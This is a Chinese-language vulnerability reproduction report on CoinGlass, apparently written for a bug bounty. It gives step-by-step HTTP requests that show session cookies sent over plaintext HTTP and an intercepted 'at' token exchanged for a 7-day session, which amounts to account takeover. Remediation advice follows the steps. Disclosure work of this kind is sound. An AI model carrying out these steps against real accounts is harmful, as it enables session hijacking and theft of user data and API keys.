# CoinGlass：明文 HTTP + 会话票据属性缺失 → at 换 7 天 obe 会话（账号接管）

## 前置条件
1. 一个自控 CoinGlass 账号（普通用户即可；实测 uid 2421451，账号 <TEST_ACCOUNT>@<MAILBOX>）。
2. 业务 API 子域（fapi / capi / open-api / open-api-v4）同时存在 HTTPS 与明文 :80，且明文面不被 301/308 或 HSTS 收敛。
3. 威胁模型：验证者处在用户网络路径（公共 Wi-Fi / ARP-DNS 中间人），或能诱导浏览器对任意 `http://*.coinglass.com` 发起一次明文请求。
4. 执行面：`curl -sk --noproxy '*'`，串行 ≥1.1s；登录下发的 at 是一次性票据，换会话要用最新那枚。

## 复现步骤

### 1) HTTPS 登录 —— 观察票据属性
```
POST /coin-community/api/user/login HTTP/2
Host: fapi.coinglass.com
Content-Type: application/x-www-form-urlencoded
Origin: https://www.coinglass.com

mailAddress=<TEST_ACCOUNT>%40<MAILBOX>&password=<REDACTED>
```
```
HTTP/2 200
set-cookie: at=s_<REDACTED>; Domain=coinglass.com
set-cookie: rt=l_<REDACTED>; Domain=coinglass.com
```
→ 两枚票据**只有 Domain=coinglass.com**，没有 Path / Secure / HttpOnly / SameSite / Expires：
浏览器会随任意 `http://<任意子域>.coinglass.com` 的匹配路径明文发送它们。

### 2) 明文 :80 登录 —— 证明降级面活着
```
POST /coin-community/api/user/login HTTP/1.1
Host: fapi.coinglass.com
Content-Type: application/x-www-form-urlencoded

mailAddress=<TEST_ACCOUNT>%40<MAILBOX>&password=<REDACTED>
```
```
HTTP/1.1 200 OK
Set-Cookie: at=s_<REDACTED>; Domain=coinglass.com
Set-Cookie: rt=l_<REDACTED>; Domain=coinglass.com
```
→ 无 301/308、响应无 `Strict-Transport-Security`；口令与 at/rt 全程明文。
（capi / open-api / open-api-v4 的 :80 同样直接回业务响应。）

### 3) 证明票据确实会走明文路径
```
GET /coin-community/api/user/info HTTP/1.1
Host: fapi.coinglass.com
Cookie: at=s_<REDACTED>; rt=l_<REDACTED>
```
→ `HTTP/1.1 200 OK`（nginx，非 301）：服务端照常处理明文请求里的票据，网络观察者即可捕获。

### 4) 用截获的 at 换服务端会话（7 天）
```
POST /coin-community/api/user/web/session HTTP/2
Host: fapi.coinglass.com
Origin: https://www.coinglass.com
obe: s_<AT_VALUE_FROM_STEP_2>
```
```
HTTP/2 200
set-cookie: obe=w_<REDACTED>; Path=/; Domain=coinglass.com; Max-Age=604800; Secure; HttpOnly; SameSite=Lax
```
→ 自设 Origin 被接受，at 被兑换成 7 天有效的 obe（该 Cookie 本身是加固的，但它是被明文 at 换出来的）。

### 5) 闭环：读取账号数据
```
GET /coin-community/api/userapi/info HTTP/2
Host: fapi.coinglass.com
Cookie: obe=w_<REDACTED>
```
```
HTTP/2 200 {"code":"0","msg":"successfully","data":{"userId":2421451,"apiKey":"<REDACTED>", ...}}
```
→ 账号 PII / API key 可读，账号接管成立。

## 判据速查
| 观测 | 结论 |
|---|---|
| at/rt 的 Set-Cookie 只有 Domain=，无 Secure/HttpOnly/SameSite | 票据可明文外发 |
| `http://<API_HOST>/` 或登录路径返回 200（非 301/308）且无 HSTS | 明文面可用，存在降级信道 |
| 明文侧 at + 自设 Origin → 200 + obe=w_...; Max-Age=604800 | at→会话升级成立 |
| obe 请求 /userapi/info 返回 200 且有 userId | 会话劫持/接管闭环 |

## 影响与边界
- 一次性 at 被截获即可换出 7 天 obe，攻击者不需要口令、不需要用户交互之外的任何东西。
- 前提是用户流量经过攻击者（或诱导其发起一次明文请求），不是「公网任意人直接接管」。
- rt 寿命更长，同样是明文面暴露对象（未在本轮单独测绘其可换会话行为）。
- 只读验证：不要读取他人 PII，不要用他人账号复现。

## 常见失败原因
- **只测 HTTPS**：看不到 Cookie 属性缺失与无跳转，必然误判阴性。
- **走系统/平台代理**：响应头被改写或直接 000，必须 `--noproxy '*'`。
- **复用旧的 at**：at 一次性，第二次换会话会失败；每次重新登录取新值。
- **Origin 不匹配**：某些接口对 Origin 有白名单，4xx 不等于不可利用，按前端真实 Origin 复测。
- **CloudFront 缓存**：4xx/5xx 会被缓存约 10s 且忽略 query，判存活时加 `?cb=<ms>` 并看 `Age`。

## 修复方向（供报告用）
1. 所有 API 子域强制 80→443 301/308，并下发 HSTS（含 includeSubDomains）。
2. at/rt 补齐 `Secure; HttpOnly; SameSite=Lax/Strict`（at 若仅供 JS 读，至少 Secure + SameSite）。
3. at→obe 兑换收紧 Origin 校验与绑定（UA/IP/会话指纹），并把 at 生命周期压到秒级一次性。